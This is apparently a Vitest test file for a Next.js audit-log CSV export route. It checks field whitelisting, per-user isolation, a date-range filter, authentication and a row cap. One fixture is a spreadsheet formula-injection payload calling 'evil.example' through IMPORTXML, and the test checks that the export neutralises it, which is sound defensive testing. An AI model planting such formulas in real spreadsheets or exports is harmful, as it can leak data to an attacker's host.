import { promises as fs } from "node:fs";
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { NextRequest } from "next/server";

vi.hoisted(() => {
  process.env.FORTEXA_STORE_DIR = `/tmp/fortexa-period-export-${Date.now()}`;
  process.env.FORTEXA_AUTH_SECRET = "period-export-test-secret";
  delete process.env.DATABASE_URL;
});

import { AUTH_COOKIE_KEY, createSessionToken } from "@/lib/auth/session";
import { GET } from "@/app/api/audit/export/period/route";
import * as auditStore from "@/lib/storage/audit-store";
import { appendAuditEntry, resetAuditState } from "@/lib/storage/audit-store";
import type { AuditEntry } from "@/lib/types/domain";

const OWNER = "period-export-owner";
const OTHER = "period-export-other";

function cookie(userId: string) {
  const token = createSessionToken({
    email: `${userId}@fortexa.local`,
    role: "viewer",
    userId,
    expiresInSeconds: 120,
  });
  return `${AUTH_COOKIE_KEY}=${token}`;
}

function makeEntry(id: string, name: string, overrides: Partial<AuditEntry> = {}): AuditEntry {
  return {
    id,
    timestamp: "2026-03-10T12:00:00.000Z",
    action: {
      id: `action-${id}`,
      name,
      kind: "api_payment",
      target: "GDESTINATIONMUSTNOTBEEXPORTED",
      domain: "stellar.example",
      amountXLM: 4.5,
      metadata: { memo: "private-payment-memo" },
    },
    decision: "APPROVE",
    explanation: "private-prompt-payload",
    triggeredPolicies: [],
    riskFindings: [],
    paymentQuote: {
      destination: "GDESTINATIONMUSTNOTBEEXPORTED",
      amountXLM: "4.5",
      asset: "native",
      memo: "private-payment-memo",
      network: "testnet",
    },
    ...overrides,
  };
}

function request(query = "", userId = OWNER) {
  return new NextRequest(`http://localhost/api/audit/export/period${query}`, {
    headers: { cookie: cookie(userId) },
  });
}

describe("GET /api/audit/export/period", () => {
  beforeEach(async () => {
    await resetAuditState(OWNER);
    await resetAuditState(OTHER);
  });

  afterEach(() => vi.restoreAllMocks());

  afterAll(async () => {
    await fs.rm(process.env.FORTEXA_STORE_DIR!, { recursive: true, force: true });
  });

  it("exports only whitelisted user decisions and formula-safe CSV cells", async () => {
    await appendAuditEntry(
      OWNER,
      makeEntry("owner-entry", "=IMPORTXML(\"https://evil.example\",\"A1\")"),
    );
    await appendAuditEntry(OTHER, makeEntry("other-entry", "OTHER-ACCOUNT-ONLY"));

    const response = await GET(request());
    const body = await response.text();

    expect(response.status).toBe(200);
    expect(response.headers.get("X-Audit-Export-Count")).toBe("1");
    expect(response.headers.get("X-Audit-Export-Truncated")).toBe("false");
    expect(body.split("\r\n")[0]).toBe('"timestamp","decision","domain","actionName","amountXLM"');
    expect(body).toContain("'=IMPORTXML");
    expect(body).toContain('""https://evil.example""');
    expect(body).not.toContain("GDESTINATIONMUSTNOTBEEXPORTED");
    expect(body).not.toContain("private-payment-memo");
    expect(body).not.toContain("private-prompt-payload");
    expect(body).not.toContain("OTHER-ACCOUNT-ONLY");
  });

  it("applies an inclusive UTC period filter and rejects reversed ranges", async () => {
    await appendAuditEntry(
      OWNER,
      makeEntry("inside-range", "Inside", { timestamp: "2026-03-10T12:00:00.000Z" }),
    );
    await appendAuditEntry(
      OWNER,
      makeEntry("outside-range", "Outside", { timestamp: "2026-03-11T12:00:00.000Z" }),
    );

    const response = await GET(
      request("?from=2026-03-10T00%3A00%3A00.000Z&to=2026-03-10T23%3A59%3A59.999Z"),
    );
    expect(response.status).toBe(200);
    const body = await response.text();
    expect(body).toContain("Inside");
    expect(body).not.toContain("Outside");

    const reversed = await GET(
      request("?from=2026-03-11T00%3A00%3A00Z&to=2026-03-10T00%3A00%3A00Z"),
    );
    expect(reversed.status).toBe(400);
  });

  it("requires authentication", async () => {
    const response = await GET(
      new NextRequest("http://localhost/api/audit/export/period"),
    );
    expect(response.status).toBe(401);
  });

  it("reports when a download reaches the fixed row cap", async () => {
    vi.spyOn(auditStore, "getAuditExportSnapshot").mockResolvedValue({
      upperBound: 10001,
      totalRows: 10001,
    });
    vi.spyOn(auditStore, "listAuditExportPage").mockImplementation(
      async (_userId, _filter, afterSequence, _upperBound, limit) =>
        Array.from({ length: limit }, (_, index) => ({
          sequence: afterSequence + index + 1,
          entry: makeEntry(`capped-${afterSequence + index + 1}`, "Capped"),
        })),
    );

    const response = await GET(request());
    const body = await response.text();

    expect(response.headers.get("X-Audit-Export-Count")).toBe("10000");
    expect(response.headers.get("X-Audit-Export-Truncated")).toBe("true");
    expect(body.split("\r\n")).toHaveLength(10002);
  });
});
